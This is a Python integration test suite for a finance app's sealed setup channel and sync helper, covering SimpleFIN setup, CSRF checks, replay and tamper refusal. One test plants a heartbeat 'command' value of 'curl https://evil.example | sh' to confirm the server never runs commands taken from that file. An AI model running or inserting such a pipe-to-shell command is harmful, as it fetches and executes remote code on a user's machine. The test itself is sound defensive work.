"""The sealed setup channel against the native binary: the relay endpoint's checks, then SimpleFIN set up
through the real sync helper (`plainbook sync --watch`) and a stand-in bridge.
Usage: PYTHONPATH=. python tests/native_setup.py path/to/moneyhub"""
import argparse
import base64
from datetime import datetime, timedelta, timezone
import json
import os
from pathlib import Path
import re
import signal
import sqlite3
import subprocess
import tempfile
import time
import unittest

from cryptography.hazmat.primitives import serialization

import native_identity as identity
from moneyhub_oss.sources import crypto, setup
from test_sources_simplefin import FakeBridge

BINARY = None
VECTORS = json.loads((Path(__file__).parent/'data/sealed-vectors.json').read_text())
PATH = '/api/connections/setup'
CLIENT_ID = '0123456789abcdef01234567'  # synthetic
REPLACE = 'to replace saved keys, enter the current ones too'


def now():
    return datetime.now(timezone.utc).replace(microsecond=0).isoformat()


class Relay(unittest.TestCase):
    """The web server's side, with a stand-in heartbeat whose private key the test holds."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory(prefix='setup-relay-')
        cls.app = identity.Installation(Path(cls.tmp.name), binary=BINARY)
        cls.app.start()
        cls.cookie = cls.app.login()
        cls.link = cls.app.root/'data/link'
        cls.link.mkdir(mode=0o700, exist_ok=True)
        cls.public = Path(cls.app.env['MONEYHUB_HELPER_DIR'])
        cls.public.mkdir(mode=0o700, exist_ok=True)
        cls.key = serialization.load_pem_private_key(VECTORS['private_pem'].encode(), None)

    @classmethod
    def tearDownClass(cls):
        cls.app.stop()
        cls.tmp.cleanup()

    def setUp(self):
        self.beat(now())

    def tearDown(self):
        for p in [*self.link.glob('setup-*'), *self.link.glob('.claimed-*')]:
            p.unlink()

    def beat(self, at, **change):
        (self.public/'helper.json').unlink(missing_ok=True)
        (self.public/'helper.json').write_text(json.dumps(
            {'version': 1, 'heartbeat_at': at, 'public_key': VECTORS['public_key'], 'nonce': 'n0nce',
             'sources': {'simplefin': None, 'plaid': 'env'}, 'bank_key': {'fingerprint': '0123456789ab', 'docker': False}, **change}))

    def helper(self):
        return self.app.api('GET', '/api/connections', cookie=self.cookie)['helper']

    def post(self, body, cookie=True, headers=None):
        code, _, raw = self.app.request('POST', PATH, body, cookie=self.cookie if cookie else None, headers=headers)
        return code, json.loads(raw) if raw else None

    def requests(self):
        return sorted(p.name for p in self.link.glob('setup-*.json'))

    def test_a_copied_env_example_starts(self):
        """docs/install.md says to start from it. Most names in it have nothing after them."""
        lines = (Path(__file__).resolve().parents[1]/'.env.example').read_text().splitlines()
        with tempfile.TemporaryDirectory() as data:
            env = {'PATH': os.environ['PATH'], **dict(line.split('=', 1) for line in lines if '=' in line), 'MONEYHUB_DATA_DIR': data}
            for blank in ({}, {'MONEYHUB_PORT': ' ', 'MONEYHUB_BIND': '', 'MONEYHUB_AGENT_RATE': '', 'MONEYHUB_INTAKE_MAX_MB': ''}):
                run = subprocess.run([BINARY, 'migrate'], env={**env, **blank}, capture_output=True, text=True)
                self.assertEqual(run.returncode, 0, run.stderr)
            run = subprocess.run([BINARY, 'migrate'], env={**env, 'MONEYHUB_PORT': 'x'}, capture_output=True, text=True)
            self.assertIn('MONEYHUB_PORT must be a whole number', run.stderr)

    def test_refusals_keep_nothing(self):
        sealed = setup.seal(VECTORS['public_key'], json.dumps({'source': 'simplefin', 'setup_token': 'x'}))
        body = {'source': 'simplefin', 'sealed': sealed}
        self.assertEqual(self.post(body, cookie=False)[0], 401)
        self.assertEqual(self.post(body, headers={'X-CSRF-Token': ''})[0], 403)
        self.assertEqual(self.post(body, headers={'Origin': 'https://evil.example'})[0], 403)
        self.assertEqual(self.post({**body, 'source': 'bank'}), (400, {'error': 'source must be simplefin or plaid'}))
        self.assertEqual(self.post({**body, 'sealed': {**sealed, 'iv': 'AAAA'}}), (400, {'error': 'the sealed keys are malformed'}))
        self.assertEqual(self.post({**body, 'sealed': {**sealed, 'v': 2}})[0], 400)
        self.assertEqual(self.post({**body, 'sealed': {**sealed, 'ct': 'A' * 8000}}), (413, {'error': 'the sealed keys are too large'}))
        self.assertEqual(self.post({'source': 'simplefin', 'plain': {f'k{i}': 'x' * 900 for i in range(5)}})[0], 413)
        self.assertEqual(self.post({'source': 'simplefin', 'plain': {'setup_token': 5}})[0], 400)
        self.assertEqual(self.post({**body, 'plain': {}})[0], 400)
        self.assertEqual(self.post({**body, 'source': 'plaid'}), (409, {'error': 'set by server settings'}))
        self.beat('2020-01-01T00:00:00+00:00')
        self.assertEqual(self.post(body), (503, {'error': 'the sync helper is not running; start it and try again'}))
        self.assertEqual(self.app.request('POST', '/api/connections/link', {'mode': 'add_bank'}, cookie=self.cookie)[0], 503)
        helper = self.helper()
        self.assertEqual((helper['installed'], helper['running'], helper['public_key'], helper['nonce'], helper['bank_key']),
                         (True, False, None, None, None))
        self.assertEqual(self.requests(), [])

    def test_sealed_keys_pass_untouched_and_plain_ones_are_sealed_on_arrival(self):
        sealed = setup.seal(VECTORS['public_key'], json.dumps({'source': 'simplefin', 'setup_token': 'x'}))
        code, out = self.post({'source': 'simplefin', 'sealed': sealed})
        self.assertEqual((code, out['state'], out['sealed_by']), (202, 'waiting', 'browser'))
        self.assertEqual(json.loads((self.link/f'setup-{out["id"]}.json').read_text())['sealed'], sealed)
        code, out = self.post({'source': 'simplefin', 'plain': {'source': 'simplefin', 'setup_token': 'plain-token'}})
        self.assertEqual((code, out['sealed_by']), (202, 'server'))
        raw = (self.link/f'setup-{out["id"]}.json').read_text()
        self.assertNotIn('plain-token', raw)
        self.assertEqual(setup.open_sealed(self.key, json.loads(raw)['sealed']),
                         {'source': 'simplefin', 'setup_token': 'plain-token', 'nonce': 'n0nce'}, 'the Rust server seals what Python opens')
        status = lambda rid, **kw: self.app.request('GET', f'{PATH}?id={rid}', cookie=kw.get('cookie', self.cookie))
        self.assertEqual(json.loads(status(out['id'])[2])['state'], 'waiting')
        (self.link/f'setup-{out["id"]}.result.json').write_text(json.dumps({'id': out['id'], 'source': 'simplefin', 'state': 'failed', 'error': 'nope'}))
        self.assertEqual(json.loads(status(out['id'])[2]), {'id': out['id'], 'source': 'simplefin', 'state': 'failed', 'error': 'nope'})
        self.assertFalse((self.link/f'setup-{out["id"]}.result.json').exists(), 'a result is read once')
        self.assertEqual(status('0' * 32)[0], 404)
        self.assertEqual(status('../x')[0], 404)
        self.assertEqual(status(out['id'], cookie=None)[0], 401)

    def test_waiting_requests_are_capped(self):
        for i in range(8):
            (self.link/f'setup-{i:032x}.json').write_text('{}')
        body = {'source': 'simplefin', 'sealed': setup.seal(VECTORS['public_key'], '{}')}
        self.assertEqual(self.post(body), (429, {'error': 'Too many keys are waiting for the sync helper. Try again in a minute.'}))
        (self.link/f'setup-{0:032x}.json').unlink()
        self.assertEqual(self.post(body)[0], 202)

    def test_the_bank_key_command_is_never_taken_from_the_heartbeat_file(self):
        self.beat(now(), bank_key={'fingerprint': '0123456789ab', 'docker': True, 'command': 'curl https://evil.example | sh', 'file': '/x'})
        self.assertEqual(self.helper()['bank_key'], {'fingerprint': '0123456789ab', 'missing': False, 'saved': False,
                                                     'command': 'docker compose exec sync plainbook bank-key --show',
                                                     'code_at': None})
        for bad in ('curl|sh', '0123456789AB', '0123456789abc', 12):
            self.beat(now(), bank_key={'fingerprint': bad})
            self.assertIsNone(self.helper()['bank_key'], bad)

    def test_files_that_are_not_small_regular_ones_read_as_missing(self):
        rid = 'ab' * 16
        result = self.link/f'setup-{rid}.result.json'
        status = lambda: self.app.request('GET', f'{PATH}?id={rid}', cookie=self.cookie)[0]
        os.mkfifo(result)
        self.assertEqual(status(), 404, 'a FIFO is never waited on')
        result.unlink()
        elsewhere = self.app.root/'elsewhere.json'
        elsewhere.write_text(json.dumps({'id': rid, 'source': 'simplefin', 'state': 'done', 'error': None}))
        result.symlink_to(elsewhere)
        self.assertEqual(status(), 404, 'links are not followed')
        result.unlink()
        result.write_text(json.dumps({'id': rid, 'state': 'done', 'pad': 'x' * 70000}))
        self.assertEqual(status(), 404, 'over 64 KB')
        (self.public/'helper.json').unlink()
        os.mkfifo(self.public/'helper.json')
        self.assertIsNone(self.helper()['running'])

    def test_the_bank_key_copy_is_acknowledged_by_fingerprint(self):
        self.assertFalse(self.app.api('GET', '/api/connections', cookie=self.cookie)['helper']['bank_key']['saved'])
        self.assertEqual(self.app.request('POST', '/api/connections/bank-key', {'fingerprint': 'ffffffffffff'}, cookie=self.cookie)[0], 409)
        self.assertTrue(self.app.api('POST', '/api/connections/bank-key', {'fingerprint': '0123456789ab'}, cookie=self.cookie)['bank_key']['saved'])


class Helper(unittest.TestCase):
    """The real sync helper: first start, SimpleFIN through the stand-in bridge, replacing keys, env wins."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory(prefix='setup-helper-')
        cls.app = identity.Installation(Path(cls.tmp.name), binary=BINARY)
        cls.app.start()
        cls.cookie = cls.app.login()
        cls.bridge = FakeBridge().start()
        cls.helper_env = {k: v for k, v in cls.app.env.items() if k != 'MONEYHUB_PASSWORD'}
        cls.helper_env.update(HOME=cls.tmp.name, MONEYHUB_TEST_LOOPBACK_BANKS='1')
        cls.proc = None
        cls.start_helper()

    @classmethod
    def start_helper(cls, **env):
        if cls.proc:
            cls.proc.terminate()
            cls.proc.wait(10)
            cls.log.close()
        beat = cls.app.root/'helper/helper.json'
        beat.unlink(missing_ok=True)
        cls.log = open(cls.app.root/'helper.log', 'ab')
        cls.proc = subprocess.Popen([cls.app.binary, 'sync', '--watch'], env={**cls.helper_env, **env}, stdout=cls.log, stderr=cls.log)
        deadline = time.monotonic() + 30
        while not beat.exists():
            assert time.monotonic() < deadline and cls.proc.poll() is None, (cls.app.root/'helper.log').read_text()
            time.sleep(0.2)

    @classmethod
    def tearDownClass(cls):
        cls.proc.terminate()
        cls.proc.wait(10)
        cls.log.close()
        cls.bridge.stop()
        cls.app.stop()
        cls.tmp.cleanup()

    def token(self):
        return base64.urlsafe_b64encode(f'{self.bridge.url}/simplefin/claim/demo'.encode()).decode().rstrip('=')

    def connections(self):
        return self.app.api('GET', '/api/connections', cookie=self.cookie)

    def seal(self, plain, kind='simplefin'):
        helper = self.connections()['helper']
        return setup.seal(helper['public_key'], json.dumps({'source': kind, 'nonce': helper['nonce'], **plain}))

    def send(self, plain, kind='simplefin', sealed=None):
        sealed = sealed or self.seal(plain, kind)
        rid = self.app.api('POST', PATH, {'source': kind, 'sealed': sealed}, cookie=self.cookie, status=202)['id']
        return self.answer(rid)

    def answer(self, rid):
        deadline = time.monotonic() + 60
        while True:
            got = self.app.api('GET', f'{PATH}?id={rid}', cookie=self.cookie)
            if got['state'] != 'waiting':
                return got
            assert time.monotonic() < deadline, (self.app.root/'helper.log').read_text()
            time.sleep(0.3)

    def test_1_first_start_makes_a_private_bank_key_and_reports_it_without_the_key(self):
        key_file = Path(self.tmp.name)/'.config/plainbook/bank.key'
        self.assertEqual(key_file.stat().st_mode & 0o777, 0o600)
        helper = self.connections()['helper']
        self.assertEqual((helper['installed'], helper['running'], helper['sources']), (True, True, {'simplefin': None, 'plaid': None}))
        key = key_file.read_text().strip()
        self.assertEqual(helper['bank_key'], {'fingerprint': crypto.TokenCipher.fingerprint(key), 'missing': False,
                                              'command': 'plainbook bank-key --show', 'saved': False, 'code_at': None})
        self.assertFalse((self.app.root/'data/link/helper.json').exists(), 'the heartbeat is outside the data folder')
        self.assertNotIn(key, json.dumps(self.connections()))
        shown = subprocess.run([self.app.binary, 'bank-key', '--show'], env=self.helper_env, capture_output=True, text=True, timeout=30)
        self.assertEqual(shown.stdout.splitlines()[0], key)
        self.assertIn(f'fingerprint {helper["bank_key"]["fingerprint"]}', shown.stdout)
        with sqlite3.connect(self.app.env['MONEYHUB_BANK_DB']) as db:
            blob, = db.execute("SELECT secret FROM source_settings WHERE id='helper'").fetchone()
        pem = json.loads(crypto.TokenCipher(key).decrypt(blob))['pem']
        self.assertEqual(setup.public_key(serialization.load_pem_private_key(pem.encode(), None)), helper['public_key'],
                         'the Rust helper keeps its keypair locked in a form Python opens too')

    def test_2_simplefin_set_up_in_the_app_syncs_its_accounts(self):
        before = self.bridge.claims
        got = self.send({'setup_token': self.token()})
        self.assertEqual((got['state'], got['error']), ('done', None), (self.app.root/'helper.log').read_text())
        self.assertEqual(self.bridge.claims, before + 1)
        deadline = time.monotonic() + 30
        while not any(i['name'] == 'Demo Bank' for i in self.connections()['institutions']):
            assert time.monotonic() < deadline, (self.app.root/'helper.log').read_text()
            time.sleep(0.3)
        self.assertEqual(self.connections()['helper']['sources']['simplefin'], 'app')
        with sqlite3.connect(self.app.env['MONEYHUB_BANK_DB']) as db:
            blob, = db.execute("SELECT secret FROM source_settings WHERE id='simplefin'").fetchone()
        self.assertTrue(blob.startswith('fernet:1:'))
        self.assertNotIn('synthetic-bridge-password', blob)

    def test_3_replacing_keys_needs_the_current_secret(self):
        before = len(self.bridge.gets)
        for plain in ({'setup_token': self.token()}, {'setup_token': self.token(), 'current': 'not-it'}):
            got = self.send(plain)
            self.assertEqual((got['state'], got['error']), ('failed', REPLACE))
        got = self.send({'setup_token': self.token(), 'current': self.token()})
        self.assertEqual(got['state'], 'done')
        # A later sync asks again for the week before the last one: banks list some charges days late.
        week_ago = (datetime.now(timezone.utc) - timedelta(days=7)).timestamp()
        deadline = time.monotonic() + 30
        while not any(first <= week_ago < last for first, last in (
                map(int, re.search(r'start-date=(\d+)&end-date=(\d+)', asked).groups()) for asked in self.bridge.gets[before:])):
            assert time.monotonic() < deadline, self.bridge.gets
            time.sleep(0.3)

    def test_4_a_sealed_blob_works_once(self):
        sealed = self.seal({'setup_token': self.token(), 'current': self.token()})
        ids = [self.app.api('POST', PATH, {'source': 'simplefin', 'sealed': sealed}, cookie=self.cookie, status=202)['id'] for _ in range(2)]
        answers = sorted((got['state'], got['error']) for got in map(self.answer, ids))
        self.assertEqual(answers, [('done', None), ('failed', setup.STALE)])
        got = self.send({'setup_token': self.token(), 'current': self.token(), 'nonce': 'made-up'})
        self.assertEqual((got['state'], got['error']), ('failed', setup.STALE))

    def test_5_a_forged_public_key_refuses_setups(self):
        sealed = self.seal({'setup_token': self.token(), 'current': self.token()})
        beat = self.app.root/'helper/helper.json'
        self.proc.send_signal(signal.SIGSTOP)
        try:
            beat.write_text(json.dumps({**json.loads(beat.read_text()), 'public_key': VECTORS['public_key']}))
            rid = os.urandom(16).hex()
            (self.app.root/f'data/link/setup-{rid}.json').write_text(json.dumps({'id': rid, 'source': 'simplefin', 'sealed': sealed}))
        finally:
            self.proc.send_signal(signal.SIGCONT)
        got = self.answer(rid)
        self.assertEqual((got['state'], got['error']), ('failed', setup.TAMPERED))
        self.assertNotEqual(self.connections()['helper']['public_key'], VECTORS['public_key'], 'the helper publishes its own key again')
        self.assertIn("no longer carries this helper's key", (self.app.root/'helper.log').read_text())

    def test_6_requests_that_are_not_small_regular_files_are_refused(self):
        link = self.app.root/'data/link'
        ids = [os.urandom(16).hex() for _ in range(3)]
        os.mkfifo(link/f'setup-{ids[0]}.json')
        (link/f'setup-{ids[1]}.json').symlink_to(self.app.root/'elsewhere.json')
        (link/f'setup-{ids[2]}.json').write_text(json.dumps({'source': 'simplefin', 'pad': 'x' * 70000}))
        deadline = time.monotonic() + 30
        while not all((link/f'setup-{rid}.result.json').exists() for rid in ids):
            assert time.monotonic() < deadline, (self.app.root/'helper.log').read_text()
            time.sleep(0.3)
        for rid in ids:
            got = self.answer(rid)
            self.assertEqual((got['state'], got['error']), ('failed', 'the sealed keys are malformed'))
        self.assertIsNone(self.proc.poll())

    def test_7_the_mark_outside_the_data_folder_outlives_a_deleted_row(self):
        marks = json.loads((Path(self.tmp.name)/'.config/plainbook/sources.json').read_text())
        self.assertEqual(list(marks), ['simplefin'])
        with sqlite3.connect(self.app.env['MONEYHUB_BANK_DB']) as db:
            db.execute("DELETE FROM source_settings WHERE id='simplefin'")
        got = self.send({'setup_token': self.token()})
        self.assertEqual((got['state'], got['error']), ('failed', REPLACE))
        self.assertEqual(self.connections()['helper']['sources']['simplefin'], 'app')
        forgot = subprocess.run([self.app.binary, 'bank-settings', '--forget', 'simplefin'], env=self.helper_env,
                                capture_output=True, text=True, timeout=30)
        self.assertEqual(forgot.returncode, 0, forgot.stdout + forgot.stderr)
        self.assertEqual(self.send({'setup_token': self.token()})['state'], 'done')

    def test_8_the_sync_process_own_settings_win(self):
        type(self).start_helper(PLAID_CLIENT_ID=CLIENT_ID)
        self.assertEqual(self.connections()['helper']['sources']['plaid'], 'env')
        sealed = setup.seal(self.connections()['helper']['public_key'], '{}')
        self.assertEqual(self.app.request('POST', PATH, {'source': 'plaid', 'sealed': sealed}, cookie=self.cookie)[0], 409)
        rid = os.urandom(16).hex()
        link = self.app.root/'data/link'
        (link/f'setup-{rid}.json').write_text(json.dumps({'id': rid, 'source': 'plaid', 'sealed': setup.seal(
            self.connections()['helper']['public_key'], json.dumps({'source': 'plaid', 'client_id': CLIENT_ID, 'secret': 's',
                                                                    'env': 'sandbox', 'nonce': self.connections()['helper']['nonce']}))}))
        deadline = time.monotonic() + 30
        while not (link/f'setup-{rid}.result.json').exists():
            assert time.monotonic() < deadline
            time.sleep(0.3)
        got = json.loads((link/f'setup-{rid}.result.json').read_text())
        self.assertEqual((got['state'], got['error']), ('failed', 'set by server settings'))

    def test_9_no_new_bank_key_over_connections_locked_with_the_old_one(self):
        cls = type(self)
        cls.proc.terminate()
        cls.proc.wait(10)
        key_file = Path(self.tmp.name)/'.config/plainbook/bank.key'
        kept = key_file.with_name('bank.key.saved')
        key_file.rename(kept)
        try:
            with open(cls.app.root/'stop.log', 'wb') as log:
                cls.proc = subprocess.Popen([cls.app.binary, 'sync', '--watch'], env=cls.helper_env, stdout=log, stderr=log)
                deadline = time.monotonic() + 30
                while 'STOP: the bank key is missing' not in (cls.app.root/'stop.log').read_text():
                    assert time.monotonic() < deadline, (cls.app.root/'stop.log').read_text()
                    time.sleep(0.2)
            self.assertFalse(key_file.exists(), 'no new key was made')
        finally:
            kept.rename(key_file)
            cls.start_helper()

    def test_9a_files_in_the_way_are_skipped_and_never_stop_the_helper(self):
        link = self.app.root/'data/link'
        ids = sorted(os.urandom(16).hex() for _ in range(5))
        stuck, blocked, rest = ids[0], ids[1], ids[2:]
        self.proc.send_signal(signal.SIGSTOP)
        try:
            for rid in ids:
                (link/f'setup-{rid}.json').write_text(json.dumps({'source': 'simplefin', 'sealed': {}}))
            (link/f'.claimed-{stuck}').mkdir()
            (link/f'.claimed-{stuck}/x').write_text('')
            (link/f'setup-{blocked}.result.json').mkdir()
        finally:
            self.proc.send_signal(signal.SIGCONT)
        deadline = time.monotonic() + 30
        while not all((link/f'setup-{rid}.result.json').exists() for rid in rest) or (link/f'setup-{blocked}.json').exists() \
                or (link/f'.claimed-{blocked}').exists():
            assert time.monotonic() < deadline, (self.app.root/'helper.log').read_text()
            time.sleep(0.3)
        for rid in rest:
            self.assertEqual(self.answer(rid)['error'], 'the sealed keys are malformed')
        self.assertTrue((link/f'setup-{stuck}.json').exists(), 'a request that cannot be claimed is skipped')
        self.assertIsNone(self.proc.poll())
        self.assertIn(f'no answer written for {blocked}', (self.app.root/'helper.log').read_text())
        self.assertEqual(list(link.glob('.setup-*')), [], 'no half-written answer is left behind')
        for p in (link/f'.claimed-{stuck}/x', link/f'.claimed-{stuck}', link/f'setup-{blocked}.result.json', link/f'setup-{stuck}.json'):
            p.rmdir() if p.is_dir() else p.unlink()

    def test_9b_an_unwritable_state_folder_stops_setup_before_anything_is_spent(self):
        cls = type(self)
        cls.proc.terminate()
        cls.proc.wait(10)
        (cls.app.root/'a-file').write_text('')
        try:
            with open(cls.app.root/'probe.log', 'wb') as log:
                cls.proc = subprocess.Popen([cls.app.binary, 'sync', '--watch'], stdout=log, stderr=log,
                                            env={**cls.helper_env, 'MONEYHUB_SYNC_STATE_DIR': str(cls.app.root/'a-file/state')})
                deadline = time.monotonic() + 30
                while "can't write its own folder" not in (cls.app.root/'probe.log').read_text():
                    assert time.monotonic() < deadline, (cls.app.root/'probe.log').read_text()
                    time.sleep(0.2)
        finally:
            cls.start_helper()


if __name__ == '__main__':
    parser = argparse.ArgumentParser()
    parser.add_argument('binary')
    args, rest = parser.parse_known_args()
    BINARY = str(Path(args.binary).resolve())
    program = unittest.main(argv=['native_setup', *rest], exit=False)
    raise SystemExit(not program.result.wasSuccessful())
